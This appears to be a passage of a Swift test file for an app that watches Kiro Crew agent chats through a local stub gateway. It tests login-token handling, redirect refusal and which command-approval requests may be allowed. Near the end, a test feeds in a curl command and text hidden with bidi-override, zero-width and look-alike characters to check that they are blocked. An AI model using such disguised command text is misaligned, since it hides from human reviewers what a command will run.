import Foundation
import XCTest
@testable import MouseHerdr

/// A stand-in for a Kiro Crew gateway: a small HTTP server on 127.0.0.1 that answers as `answer`
/// says and remembers what it was asked.
final class StubGateway {
    struct Request {
        var method = "", path = "", headers: [String: String] = [:], body = Data()
        var json: [String: Any] { (try? JSONSerialization.jsonObject(with: body)) as? [String: Any] ?? [:] }
        /// The path without its query.
        var route: String { path.components(separatedBy: "?")[0] }
        var login: String? {
            headers["authorization"]?.replacingOccurrences(of: "Bearer ", with: "")
                ?? headers["cookie"]?.components(separatedBy: "=").dropFirst().joined(separator: "=")
        }
    }
    struct Response {
        var status = 200, headers: [String: String] = [:], body: Any = [String: Any]()
        /// Hang up without a word, once the request has been read.
        var silent = false
        var delay: TimeInterval = 0
        static func no(_ status: Int, _ code: String) -> Response { Response(status: status, body: ["error": ["code": code]]) }
    }

    let port: Int
    private var address = sockaddr_in()
    private let lock = NSLock()
    private var stopped = false
    private let closed = DispatchSemaphore(value: 0)
    private var log: [Request] = []
    private var handler: (Request) -> Response = { _ in Response() }

    var answer: (Request) -> Response {
        get { lock.lock(); defer { lock.unlock() }; return handler }
        set { lock.lock(); handler = newValue; lock.unlock() }
    }
    var requests: [Request] { lock.lock(); defer { lock.unlock() }; return log }

    private static func newSocket() -> Int32 {
        #if os(Linux)
        return socket(AF_INET, Int32(SOCK_STREAM.rawValue), 0)
        #else
        return socket(AF_INET, SOCK_STREAM, 0)
        #endif
    }

    init() throws {
        let fd = Self.newSocket()
        var address = sockaddr_in()
        address.sin_family = sa_family_t(AF_INET)
        address.sin_addr.s_addr = inet_addr("127.0.0.1")
        var size = socklen_t(MemoryLayout<sockaddr_in>.size)
        let bound = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, size) } }
        guard fd >= 0, bound == 0, listen(fd, 64) == 0 else { throw NSError(domain: "stub", code: Int(errno)) }
        _ = withUnsafeMutablePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(fd, $0, &size) } }
        port = Int(UInt16(bigEndian: address.sin_port))
        self.address = address
        Thread.detachNewThread { [self] in
            while true {
                let client = accept(fd, nil, nil)
                if isStopped { if client >= 0 { close(client) }; break }
                guard client >= 0 else { continue }
                Thread.detachNewThread { self.serve(client) }
            }
            close(fd)
            closed.signal()
        }
    }

    private var isStopped: Bool { lock.lock(); defer { lock.unlock() }; return stopped }

    /// Nothing listens on the port once this returns. Only the thread that accepts closes the
    /// socket: closed from here, its number could go to the next stub while that thread still
    /// used it, and the thread would then take, and drop, a connection meant for that stub.
    func stop() {
        lock.lock()
        let first = !stopped
        stopped = true
        lock.unlock()
        guard first else { return }
        // A connection is what wakes a thread that waits in accept.
        let knock = connection()
        closed.wait()
        close(knock)
    }

    private func connection() -> Int32 {
        let fd = Self.newSocket()
        #if !os(Linux)
        var on: Int32 = 1
        setsockopt(fd, SOL_SOCKET, SO_NOSIGPIPE, &on, socklen_t(MemoryLayout<Int32>.size))
        #endif
        _ = withUnsafePointer(to: &address) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { connect(fd, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) }
        }
        return fd
    }

    /// Whether one request on one connection is answered. URLSession may send a lost look again,
    /// which would hide the loss.
    func answersAtOnce() -> Bool {
        let fd = connection()
        defer { close(fd) }
        let ask = [UInt8]("GET / HTTP/1.1\r\n\r\n".utf8)
        var byte: UInt8 = 0
        return send(fd, ask, ask.count, 0) == ask.count && recv(fd, &byte, 1, 0) == 1
    }

    private func serve(_ client: Int32) {
        defer { close(client) }
        #if !os(Linux)
        var on: Int32 = 1
        setsockopt(client, SOL_SOCKET, SO_NOSIGPIPE, &on, socklen_t(MemoryLayout<Int32>.size))
        #endif
        var data = Data(), chunk = [UInt8](repeating: 0, count: 65536)
        var head: Range<Data.Index>?, wanted = 0
        var request = Request()
        while true {
            let n = recv(client, &chunk, chunk.count, 0)
            guard n > 0 else { return }
            data.append(contentsOf: chunk[0..<n])
            if head == nil, let end = data.range(of: Data("\r\n\r\n".utf8)) {
                head = end
                let lines = String(decoding: data[..<end.lowerBound], as: UTF8.self).components(separatedBy: "\r\n")
                let first = lines[0].components(separatedBy: " ")
                (request.method, request.path) = (first[0], first[1])
                for line in lines.dropFirst() {
                    guard let colon = line.firstIndex(of: ":") else { continue }
                    request.headers[line[..<colon].lowercased()] = line[line.index(after: colon)...].trimmingCharacters(in: .whitespaces)
                }
                wanted = Int(request.headers["content-length"] ?? "") ?? 0
            }
            if let head, data.count - head.upperBound >= wanted { request.body = data[head.upperBound...]; break }
        }
        lock.lock()
        log.append(request)
        let handler = handler
        lock.unlock()
        let response = handler(request)
        if response.delay > 0 { Thread.sleep(forTimeInterval: response.delay) }
        if response.silent { return }
        let body = response.body as? Data ?? (try? JSONSerialization.data(withJSONObject: response.body)) ?? Data()
        var text = "HTTP/1.1 \(response.status) X\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: \(body.count)\r\n"
        for (name, value) in response.headers { text += "\(name): \(value)\r\n" }
        let out = Data((text + "\r\n").utf8) + body
        out.withUnsafeBytes { bytes in
            var sent = 0
            while sent < bytes.count {
                let n = send(client, bytes.baseAddress! + sent, bytes.count - sent, 0)
                if n <= 0 { return }
                sent += n
            }
        }
    }
}

/// Reading and answering Kiro Crew chats. The replies are the shapes that Kiro Crew 0.17.0 and
/// 0.19 gave when they were asked the same.
final class CrewTests: XCTestCase {
    private typealias Request = StubGateway.Request
    private typealias Response = StubGateway.Response

    private var scratch: URL!
    private var stub: StubGateway!
    private var gateway: CrewGateway!

    override func setUpWithError() throws {
        scratch = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("mh-crew-" + UUID().uuidString.prefix(8))
        try FileManager.default.createDirectory(at: scratch, withIntermediateDirectories: true)
        Log.override = scratch.appendingPathComponent("log")
        stub = try StubGateway()
        try logins("""
        echo "login-number-$(wc -l < '\(calls.path)' | tr -d ' ')-abcdefgh"
        """)
        let port = stub.port
        gateway = CrewGateway { [port] }
        gateway.allow(true)
    }

    override func tearDown() {
        gateway.allow(false)
        stub.stop()
        unsetenv("MOUSEHERDR_KIROCREW")
        Log.drain()
        Log.override = nil
        try? FileManager.default.removeItem(at: scratch)
    }

    // MARK: Helpers

    private var calls: URL { scratch.appendingPathComponent("calls") }
    /// How often, and with what, `kirocrew` was run.
    private var ran: [String] { ((try? String(contentsOf: calls, encoding: .utf8)) ?? "").split(separator: "\n").map(String.init) }

    /// A stand-in for the `kirocrew` command that notes each call and then does as `script` says.
    private func logins(_ script: String) throws {
        let file = scratch.appendingPathComponent("kirocrew")
        try "#!/bin/sh\necho \"$@\" >> '\(calls.path)'\n\(script)\n".write(to: file, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: file.path)
        setenv("MOUSEHERDR_KIROCREW", file.path, 1)
    }

    private func logged() -> String {
        Log.drain()
        return (try? String(contentsOf: scratch.appendingPathComponent("log"), encoding: .utf8)) ?? ""
    }

    /// What a gateway says, by route. Anything else is not there.
    private func serve(_ routes: [String: Any]) {
        stub.answer = { request in
            if request.route == "/api/health" { return Response(body: ["app": "kirocrew"]) }
            guard let body = routes["\(request.method) \(request.route)"] ?? routes[request.route] else { return .no(404, "not_found") }
            return body as? Response ?? Response(body: body)
        }
    }

    private func list(_ rows: [[String: Any]]) -> [String: Any] { ["object": "list", "data": rows, "has_more": false] }

    private func chat(_ id: String, _ status: String, title: Any = "Fix the build", parent: Any = NSNull()) -> [String: Any] {
        ["id": id, "object": "chat", "title": title, "parent_id": parent, "status": status,
         "created_at": 1798703235, "last_turn_at": 1798703239, "last_activity_at": 1798703240]
    }

    private func approval(_ id: String, _ slot: Any, _ command: String, chat: String? = nil, truncated: Bool = false,
                          job: Any = NSNull()) -> [String: Any] {
        let input = String(decoding: try! JSONSerialization.data(withJSONObject: ["command": command, "__toolUsePurpose": "why"], options: .sortedKeys), as: UTF8.self)
        var row: [String: Any] = ["id": id, "object": "approval", "conversation": slot, "tool": "Bash", "reason": "why",
                                  "arguments": ["input": input, "length": input.count, "truncated": truncated],
                                  "state": "pending", "created_at": 1798703331, "background_request": job]
        if let chat { row["crew"] = ["chat": chat] }
        return row
    }

    private func look() -> (chats: [CrewChat], finished: Set<String>)? {
        guard case .chats(let chats, let finished) = CrewLocal(gateway).look() else { return nil }
        return (chats, finished)
    }

    /// Let the main thread get on with things until `done` says so, or the time is up.
    private func wait(_ seconds: TimeInterval = 10, until done: () -> Bool) {
        let end = Date().addingTimeInterval(seconds)
        while !done(), Date() < end { RunLoop.main.run(until: Date().addingTimeInterval(0.02)) }
    }

    // MARK: The stand-in itself

    func testAStoppedStubTakesNothingFromTheNext() throws {
        for round in 1...100 {
            try StubGateway().stop()
            let next = try StubGateway()
            defer { next.stop() }
            guard next.answersAtOnce() else { return XCTFail("round \(round): its connection was dropped") }
        }
    }

    // MARK: The login

    func testTheLoginGoesInAHeaderAndNowhereElse() {
        serve(["/v1/crew/chats": list([]), "/api/instances": ["instances": [[String: Any]]()]])
        _ = gateway.send("GET", "/v1/crew/chats")
        _ = gateway.send("GET", "/api/instances")
        XCTAssertEqual(ran, ["token --bearer --ttl 15m --port \(stub.port)"], "one login serves both kinds of route")
        let asked = stub.requests
        XCTAssertEqual(asked.map(\.route), ["/api/health", "/v1/crew/chats", "/api/instances"])
        XCTAssertNil(asked[0].login, "looking whether it is there carries no login")
        XCTAssertEqual(asked[1].headers["authorization"], "Bearer login-number-1-abcdefgh")
        XCTAssertEqual(asked[2].headers["cookie"], "mc_token_\(stub.port)=login-number-1-abcdefgh")
        XCTAssertNil(asked[2].headers["authorization"])
        XCTAssertFalse(asked.contains { $0.path.contains("login-number") })
        XCTAssertFalse(logged().contains("login-number"))
    }

    func testNothingIsAskedForWhileKiroCrewIsOff() {
        gateway.allow(false)
        serve(["/v1/crew/chats": list([])])
        guard case .noLogin = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("it was sent") }
        let watcher = CrewWatcher(gateway: gateway)
        watcher.look(closely: true)
        wait(0.3) { false }
        XCTAssertEqual(watcher.status, .off)
        XCTAssertEqual(ran, [])
        XCTAssertEqual(stub.requests.count, 0)
    }

    func testATurnedDownLoginIsRenewedAndALookSentAgain() {
        stub.answer = { [unowned self] request in
            if request.route == "/api/health" { return Response(body: ["app": "kirocrew"]) }
            return request.login == "login-number-1-abcdefgh" ? .no(401, "invalid_token") : Response(body: self.list([]))
        }
        XCTAssertNotNil(gateway.send("GET", "/v1/crew/chats").json)
        XCTAssertEqual(ran.count, 2)
        // The dashboard's routes say it another way.
        stub.answer = { request in
            if request.route == "/api/health" { return Response(body: ["app": "kirocrew"]) }
            return request.login == "login-number-2-abcdefgh"
                ? Response(status: 403, headers: ["X-Auth-Required": "true"], body: ["error": "Token expired", "code": "forbidden"])
                : Response(body: ["instances": [[String: Any]]()])
        }
        XCTAssertNotNil(gateway.send("GET", "/api/instances").json)
        XCTAssertEqual(ran.count, 3)
    }

    func testALookIsSentAgainOnlyOnce() {
        stub.answer = { $0.route == "/api/health" ? Response(body: ["app": "kirocrew"]) : .no(401, "invalid_token") }
        guard case .refused(401, _) = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("not turned down") }
        XCTAssertEqual(stub.requests.filter { $0.route == "/v1/crew/chats" }.count, 2)
    }

    func testAnAnswerIsNeverSentTwice() {
        var decisions: [Response] = [.no(401, "invalid_token"), Response(silent: true), .no(503, "instance_unavailable"), .no(500, "internal_error")]
        stub.answer = { $0.route == "/api/health" ? Response(body: ["app": "kirocrew"]) : decisions.removeFirst() }
        let local = CrewLocal(gateway)
        XCTAssertEqual(local.answer("apr_1", allow: true), .refused)      // turned down at the door, so not taken
        XCTAssertEqual(local.answer("apr_1", allow: true), .unknown)      // hung up on: who knows
        XCTAssertEqual(local.answer("apr_1", allow: true), .unknown)
        XCTAssertEqual(local.answer("apr_1", allow: true), .unknown)
        XCTAssertEqual(stub.requests.filter { $0.method == "POST" }.count, 4, "one for each time it was asked for")
    }

    func testAnAnswerThatTakesTooLongIsUnknown() {
        stub.answer = { $0.route == "/api/health" ? Response(body: ["app": "kirocrew"]) : Response(body: ["state": "allowed"], delay: 3) }
        guard case .unknown = gateway.send("POST", "/v1/crew/owner/approvals/apr_1/decision", body: ["decision": "allow"], timeout: 1) else {
            return XCTFail("it can't be known")
        }
        XCTAssertEqual(stub.requests.filter { $0.method == "POST" }.count, 1)
        XCTAssertEqual(CrewLocal.outcome(.unknown) { _ in true }, .unknown)
    }

    func testARedirectIsNotFollowed() throws {
        let other = try StubGateway()
        defer { other.stop() }
        stub.answer = { request in
            if request.route == "/api/health" { return Response(body: ["app": "kirocrew"]) }
            return Response(status: 307, headers: ["Location": "http://127.0.0.1:\(other.port)/v1/crew/chats"])
        }
        guard case .refused(307, _) = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("followed") }
        guard case .refused(307, _) = gateway.send("POST", "/v1/crew/owner/approvals/apr_1/decision", body: [:]) else { return XCTFail("followed") }
        XCTAssertEqual(other.requests.count, 0)
    }

    func testSomethingElseOnThePortGetsNoLogin() {
        stub.answer = { _ in Response(body: ["app": "something-else"]) }
        guard case .unreachable = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("it was sent") }
        XCTAssertEqual(ran, [])
        XCTAssertEqual(stub.requests.map(\.route), ["/api/health"])
    }

    func testADeadGatewayIsAskedForNoLogin() {
        stub.stop()
        XCTAssertEqual(CrewLocal(gateway).look(), .notRunning)
        XCTAssertEqual(ran, [])
    }

    func testAGatewayThatDiesLosesItsLogin() throws {
        serve(["/v1/crew/chats": list([])])
        XCTAssertNotNil(gateway.send("GET", "/v1/crew/chats").json)
        XCTAssertNotNil(gateway.port)
        stub.stop()
        guard case .unreachable = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("it is gone") }
        XCTAssertNil(gateway.port, "what listens there next is checked before it is sent a login")
    }

    func testAConnectionThatBreaksLosesTheLogin() {
        serve(["/v1/crew/chats": list([])])
        XCTAssertNotNil(gateway.send("GET", "/v1/crew/chats").json)
        stub.answer = { _ in Response(silent: true) }       // hangs up on it, as a gateway that is killed does
        guard case .unknown = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("it can't be known") }
        // Something else has the port now.
        stub.answer = { _ in Response(body: ["app": "something-else"]) }
        let before = stub.requests.count
        guard case .unreachable = gateway.send("GET", "/v1/crew/chats") else { return XCTFail("it was sent") }
        XCTAssertEqual(stub.requests.dropFirst(before).map(\.route), ["/api/health"])
        XCTAssertFalse(stub.requests.dropFirst(before).contains { $0.login != nil })
    }

    func testASlowAnswerKeepsTheLogin() {
        serve(["/v1/crew/chats": Response(delay: 2)])
        guard case .unknown = gateway.send("GET", "/v1/crew/chats", timeout: 1) else { return XCTFail("it can't be known") }
        XCTAssertNotNil(gateway.port, "one crew that hangs would have a new login asked for each time")
    }

    func testABusyGatewayIsNotCalledNotRunning() {
        serve(["/v1/crew/chats": list([chat("chat_a", "idle")]), "/v1/crew/owner/approvals": list([]),
               "/api/instances": ["instances": [crew("a", "Laptop")]], "/api/instances/a/chat-slots": [slot("chat-1")]])
        let watcher = CrewWatcher(gateway: gateway)
        watcher.turn(on: true)
        wait { watcher.status.isRunning && watcher.chats.count == 2 }
        gateway.allow(true)         // the login has to be renewed
        stub.answer = { _ in Response(body: ["app": "kirocrew"], delay: 4.5) }
        watcher.look(closely: true)
        wait { watcher.status == .notAnswering && watcher.remotes.first?.state == .notAnswering }
        XCTAssertEqual(watcher.status, .notAnswering)
        XCTAssertEqual(watcher.chats.map(\.id), ["crew::chat_a", "crew:a:chat-1"])
        XCTAssertEqual(CrewLocal.outcome(.busy) { _ in true }, .refused, "it was not sent")
        watcher.turn(on: false)
    }

    func testTurningItOffStopsTheSearchForAGateway() throws {
        let other = try StubGateway()
        defer { other.stop() }
        for stub in [stub!, other] { stub.answer = { _ in Response(body: ["app": "kirocrew"]) } }
        try logins("sleep 1; exit 1")
        let ports = [stub.port, other.port], gateway = CrewGateway { ports }
        gateway.allow(true)
        let done = expectation(description: "answered")
        DispatchQueue.global().async { _ = gateway.send("GET", "/v1/crew/chats"); done.fulfill() }
        wait { !self.ran.isEmpty }
        gateway.allow(false)
        wait(for: [done], timeout: 5)
        XCTAssertEqual(ran.count, 1)
        XCTAssertEqual(other.requests.count, 0)
    }

    func testWhatIsNotALoginIsNotUsed() throws {
        serve(["/v1/crew/chats": list([])])
        for script in ["echo 'two words that are long enough'", "echo short", "echo long-enough-but-it-failed-abc; exit 1", "true"] {
            try logins(script)
            gateway.allow(true)
            XCTAssertEqual(CrewLocal(gateway).look(), .noLogin, script)
        }
        XCTAssertFalse(stub.requests.contains { $0.login != nil })
        // Turned down, it does not run the command over and over.
        let before = ran.count
        XCTAssertEqual(CrewLocal(gateway).look(), .noLogin)
        XCTAssertEqual(ran.count, before)
        XCTAssertFalse(logged().contains("long-enough"))
    }

    func testTurningItOffWhileALoginIsBeingFetchedThrowsThatAway() throws {
        try logins("sleep 1; echo login-that-came-too-late-abc")
        serve(["/v1/crew/chats": list([])])
        let done = expectation(description: "answered")
        DispatchQueue.global().async { [gateway] in
            if case .noLogin = gateway!.send("GET", "/v1/crew/chats") { done.fulfill() }
        }
        Thread.sleep(forTimeInterval: 0.5)
        let start = Date()
        gateway.allow(false)
        XCTAssertLessThan(Date().timeIntervalSince(start), 0.2, "the window must not wait for it")
        wait(for: [done], timeout: 5)
        XCTAssertNil(gateway.port)
        XCTAssertFalse(stub.requests.contains { $0.login != nil })
    }

    // MARK: Chats

    func testChatsAreRead() throws {
        serve(["/v1/crew/chats": list([
            chat("chat_a", "needs_input"), chat("chat_b", "running", title: NSNull()), chat("chat_c", "running", parent: "chat_b"),
            chat("chat_d", "needs_choice"), chat("chat_e", "something_new"), chat("../x", "idle"), ["nonsense": 1],
        ]), "/v1/crew/owner/approvals": list([])])
        let chats = try XCTUnwrap(look()?.chats)
        XCTAssertEqual(chats.map(\.key), ["chat_a", "chat_b", "chat_c", "chat_d", "chat_e"])
        XCTAssertEqual(chats.map(\.state), [.waiting, .running, .running, .waiting, .idle])
        XCTAssertEqual(chats[1].title, "Untitled chat")
        XCTAssertEqual(chats[1].helpers, 1)
        // 0.17 can't list questions, so what is asked can only be answered there.
        XCTAssertEqual(chats[0].wait, .elsewhere("It has a question for you. Answer it in Kiro Crew.", id: "question"))
        XCTAssertEqual(chats[3].wait, .elsewhere("It offers choices. Pick one in Kiro Crew.", id: "choices"))
        let old = CrewLocal.chat(chat("chat_d", "needs_choice"), now: Date(timeIntervalSince1970: 1798703240 + 90000))
        XCTAssertEqual(old?.state, .idle, "choices offered long ago are nobody's to wait for")
    }

    func testAnUnchangedListIsUsedAgain() throws {
        var routes: [String: Any] = ["/v1/crew/owner/approvals": list([])]
        routes["/v1/crew/chats"] = Response(headers: ["ETag": "W/\"1\""], body: list([chat("chat_a", "idle")]))
        serve(routes)
        let local = CrewLocal(gateway)
        guard case .chats(let first, _) = local.look() else { return XCTFail("no chats") }
        routes["/v1/crew/chats"] = Response(status: 304)
        serve(routes)
        guard case .chats(let second, _) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(first, second)
        XCTAssertEqual(second.count, 1)
        XCTAssertEqual(stub.requests.last { $0.route == "/v1/crew/chats" }?.headers["if-none-match"], "W/\"1\"")
    }

    func testAGatewayWithoutTheseRoutesIsTooOld() {
        serve([:])
        XCTAssertEqual(CrewLocal(gateway).look(), .tooOld)
    }

    func testFinishedTurnsComeFromTheEvents() {
        func event(_ seq: Int, _ chat: String, _ result: String) -> [String: Any] {
            ["seq": seq, "type": "chat.turn.completed", "data": ["chat": chat, "turn": 1, "result": result]]
        }
        var events: Any = ["events": [[String: Any]](), "latest_seq": 7]
        stub.answer = { [unowned self] request in
            switch request.route {
            case "/api/health": return Response(body: ["app": "kirocrew"])
            case "/v1/crew/chats": return Response(body: self.list([self.chat("chat_a", "idle"), self.chat("chat_b", "idle")]))
            case "/v1/crew/events": return events as? Response ?? Response(body: events)
            default: return Response(body: self.list([]))
            }
        }
        let local = CrewLocal(gateway)
        func finished() -> Set<String> { if case .chats(_, let f) = local.look() { return f }; return ["none"] }
        XCTAssertEqual(finished(), [], "what happened before is not news")
        events = ["events": [event(8, "chat_a", "completed"), event(9, "chat_b", "failed")], "latest_seq": 9]
        XCTAssertEqual(finished(), ["chat_a"])
        XCTAssertTrue(stub.requests.contains { $0.path == "/v1/crew/events?since=7&limit=1000" })
        events = Response.no(410, "resync_required")
        XCTAssertEqual(finished(), [])
        events = ["events": [[String: Any]](), "latest_seq": 2]
        XCTAssertEqual(finished(), [])
        XCTAssertEqual(stub.requests.last { $0.route == "/v1/crew/events" }?.path, "/v1/crew/events?limit=0")
    }

    func testAFinishedTurnIsToldOfOnceItsChatIsAtRest() {
        var chats: Any = list([]), events: [[String: Any]] = []
        stub.answer = { [unowned self] request in
            switch request.route {
            case "/api/health": return Response(body: ["app": "kirocrew"])
            case "/v1/crew/chats": return chats as? Response ?? Response(body: chats)
            case "/v1/crew/events": return Response(body: ["events": events, "latest_seq": 7])
            default: return Response(body: self.list([]))
            }
        }
        let local = CrewLocal(gateway)
        _ = local.look()
        events = [["seq": 8, "type": "chat.turn.completed", "data": ["chat": "chat_a", "result": "completed"]]]
        chats = Response.no(500, "internal_error")
        XCTAssertEqual(local.look(), .notAnswering, "an error is not the same as not running")
        events = []
        chats = list([chat("chat_a", "running")])
        guard case .chats(_, let early) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(early, [])
        chats = list([chat("chat_a", "idle")])
        guard case .chats(_, let late) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(late, ["chat_a"])
        guard case .chats(_, let after) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(after, [])
    }

    func testAStoppedTurnTakesBackTheEndOfTheOneBefore() {
        var state = "running", events: [[String: Any]] = []
        stub.answer = { [unowned self] request in
            switch request.route {
            case "/api/health": return Response(body: ["app": "kirocrew"])
            case "/v1/crew/chats": return Response(body: self.list([self.chat("chat_a", state)]))
            case "/v1/crew/events": return Response(body: ["events": events, "latest_seq": 7])
            default: return Response(body: self.list([]))
            }
        }
        func end(_ seq: Int, _ result: String) -> [String: Any] {
            ["seq": seq, "type": "chat.turn.completed", "data": ["chat": "chat_a", "result": result]]
        }
        let local = CrewLocal(gateway)
        func finished() -> Set<String> { if case .chats(_, let f) = local.look() { return f }; return ["none"] }
        _ = finished()
        events = [end(8, "completed")]
        XCTAssertEqual(finished(), [], "the next turn has begun already")
        (state, events) = ("idle", [end(9, "cancelled")])
        XCTAssertEqual(finished(), [])
        events = [end(10, "completed"), end(11, "cancelled")]
        XCTAssertEqual(finished(), [])
        events = [end(12, "cancelled"), end(13, "completed")]
        XCTAssertEqual(finished(), ["chat_a"])
    }

    func testAStopIsHeardOfBeforeAnEndIsTold() {
        // The first turn ends well while the next is at work already, and that one is stopped...
        for lost in [true, false] {
            var state = "running", events: [Response] = []
            let none = Response(body: ["events": [[String: Any]](), "latest_seq": 7])
            func end(_ seq: Int, _ result: String) -> Response {
                Response(body: ["events": [["seq": seq, "type": "chat.turn.completed", "data": ["chat": "chat_a", "result": result]]]])
            }
            stub.answer = { [unowned self] request in
                switch request.route {
                case "/api/health": return Response(body: ["app": "kirocrew"])
                case "/v1/crew/chats": return Response(body: self.list([self.chat("chat_a", state)]))
                case "/v1/crew/events": return events.isEmpty ? none : events.removeFirst()
                default: return Response(body: self.list([]))
                }
            }
            let local = CrewLocal(gateway)
            func finished() -> Set<String> { if case .chats(_, let f) = local.look() { return f }; return ["none"] }
            _ = finished()
            events = [end(8, "completed")]
            XCTAssertEqual(finished(), [])
            state = "idle"
            // ...while the events can't be read, or just after they were.
            events = lost ? [.no(503, ""), .no(503, "")] : [none, end(9, "cancelled")]
            XCTAssertEqual(finished(), [])
            events = lost ? [end(9, "cancelled")] : []
            XCTAssertEqual(finished(), [])
        }
    }

    // MARK: Approvals

    func testARequestIsNotNewsAgainAfterAReadThatFailed() {
        let good: Any = list([approval("apr_9", NSNull(), "ls", job: ["id": "cron:1"])])
        serve(["/v1/crew/chats": list([]), "/v1/crew/owner/approvals": good])
        let local = CrewLocal(gateway)
        guard case .chats(let first, _) = local.look() else { return XCTFail("no chats") }
        serve(["/v1/crew/chats": list([]), "/v1/crew/owner/approvals": Response.no(503, "instance_unavailable")])
        guard case .chats(let second, _) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(second.map(\.id), first.map(\.id))
        XCTAssertEqual(second.first?.wait, .elsewhere("It is asking for an approval."), "what is old can't be answered")
        serve(["/v1/crew/chats": list([]), "/v1/crew/owner/approvals": list([])])
        guard case .chats(let third, _) = local.look() else { return XCTFail("no chats") }
        XCTAssertEqual(third, [])
    }

    func testAnApprovalGoesWithItsChat() throws {
        let row: [String: Any] = ["key": "chat-1-17", "pending_approval_info": card(for: approval("apr_1", "chat-1-17", "npm publish"))]
        for chatID in ["chat_a", nil] {      // newer gateways name the chat, 0.17 has to be asked
            serve(["/v1/crew/chats": list([chat("chat_a", "needs_approval")]),
                   "/v1/crew/owner/approvals": list([approval("apr_1", "chat-1-17", "npm publish", chat: chatID), approval("apr_2", "chat-1-17", "ls")]),
                   "/api/chat/slots": [row], "/api/chat/slots/chat-1-17": ["crew_chat_id": "chat_a"]])
            let chats = try XCTUnwrap(look()?.chats)
            XCTAssertEqual(chats.count, 1)
            XCTAssertEqual(chats[0].slot, "chat-1-17")
            XCTAssertEqual(chats[0].wait, .approval(CrewApproval(target: .local(id: "apr_1"), tool: "Bash", command: "npm publish", blocked: nil)))
        }
    }

    func testABackgroundJobsApprovalHasAPlaceOfItsOwn() throws {
        serve(["/v1/crew/chats": list([]), "/v1/crew/owner/approvals": list([approval("apr_9", NSNull(), "ls", job: ["source": "cron"])])])
        let found = try XCTUnwrap(look()?.chats.first)
        XCTAssertEqual(found.title, "Background job")
        XCTAssertEqual(found.state, .waiting)
        guard case .approval(let approval)? = found.wait else { return XCTFail("no approval") }
        XCTAssertNil(approval.blocked)
    }

    /// The dashboard's card for the same request.
    private func card(for row: [String: Any], _ more: [String: Any] = [:]) -> [String: Any] {
        ["origin": "native", "tool": "Bash", "tool_kind": "execute", "tool_input": (row["arguments"] as! [String: Any])["input"]!].merging(more) { $1 }
    }

    func testAllowIsNotOfferedWhenAYesWouldMeanMore() {
        func blocked(_ row: [String: Any], _ cards: [[String: Any]]?) -> String? { CrewLocal.approval(row, cards: cards)?.blocked }
        let ls = approval("apr_1", "s", "ls")
        XCTAssertNil(blocked(ls, [card(for: ls, ["trust_grantable": "1", "session_allow": ""])]))
        XCTAssertNil(blocked(approval("apr_1", NSNull(), "ls", job: ["id": "cron:1", "source": "cron"]), nil))
        for mark in ["deny_override", "deny_override_rule", "aws_first_use", "soft_confirm", "session_allow"] {
            XCTAssertNotNil(blocked(ls, [card(for: ls, [mark: "1"])]), mark)
            XCTAssertNotNil(blocked(approval("apr_1", NSNull(), "ls", job: [mark: "1"]), nil), mark)
            // A sub-agent's request has a chat too, whose one card may be about something else.
            XCTAssertNotNil(blocked(approval("apr_1", "s", "ls", job: [mark: "1"]), [card(for: ls)]), mark)
        }
        XCTAssertNotNil(blocked(ls, nil), "the marks could not be read")
        XCTAssertNotNil(blocked(ls, []))
        XCTAssertNotNil(blocked(ls, [card(for: approval("apr_2", "s", "pwd"))]), "that card is another request's")
        XCTAssertNil(blocked(ls, [card(for: ls), card(for: approval("apr_2", "s", "pwd"), ["soft_confirm": "1"])]), "and so is that mark")
        XCTAssertNotNil(blocked(ls, [card(for: ls, ["tool": "Warning: UNVERIFIED child request"])]))
        XCTAssertNotNil(blocked(ls, [card(for: ls, ["tool_kind": "other"])]))
        XCTAssertNotNil(blocked(approval("apr_1", NSNull(), "ls"), nil))
        // An app's lasting access, and a whole task.
        XCTAssertNotNil(blocked(approval("apr_1", NSNull(), "ls", job: ["id": "host-exec-grant-notes"]), nil))
        XCTAssertNotNil(blocked(approval("apr_1", NSNull(), "ls", job: ["id": "task", "run_task_id": "t1"]), nil))
        // A tool that edits files calls what it does a command too.
        var edit = approval("apr_1", NSNull(), "ls", job: ["id": "cron:1"])
        edit["arguments"] = ["input": #"{"command":"insert","path":"/x","content":"y"}"#, "length": 9, "truncated": false]
        XCTAssertNotNil(blocked(edit, nil))
    }

    func testAllowIsOfferedOnlyForACommandThatIsAllThere() {
        var row = approval("apr_1", "s", "ls", truncated: true)
        XCTAssertNotNil(CrewLocal.approval(row, cards: [card(for: row)])?.blocked)
        for input in ["", "{}", "not json", #"{"id": 42}"#, #"{"command": ""}"#, #"{"command": ["ls"]}"#] {
            row["arguments"] = ["input": input, "length": input.count, "truncated": false]
            XCTAssertNotNil(CrewLocal.approval(row, cards: [card(for: row)])?.blocked, input)
            // The name of such a call is a title that the agent may have written itself.
            XCTAssertNotNil(CrewRemotes.approval(["origin": "native", "tool": "Show ticket 42", "tool_kind": "execute", "tool_input": input,
                                                  "request_id": "0", "request_mid": "m-1"], slot: "s")?.blocked, input)
        }
        row["arguments"] = nil
        XCTAssertNotNil(CrewLocal.approval(row, cards: [[:]])?.blocked)
        XCTAssertNil(CrewRead.blocked("git commit -m 'été' && echo 日本\n\tdone", cut: false))
        for text in ["curl [REDACTED]", "ls\n… [truncated at 1,048,576 bytes]", "echo \u{202E}hidden", "ls\u{200B}", "ls\u{00A0}x", "a\u{0007}b", "a\u{2028}b",
                     "x\u{3164}y", "cp \u{05D0}\u{05D0} \u{05D1}\u{05D1}", "cp \u{0627} \u{0628}", "ls \u{2800}x", "a\u{20DD}b"] {
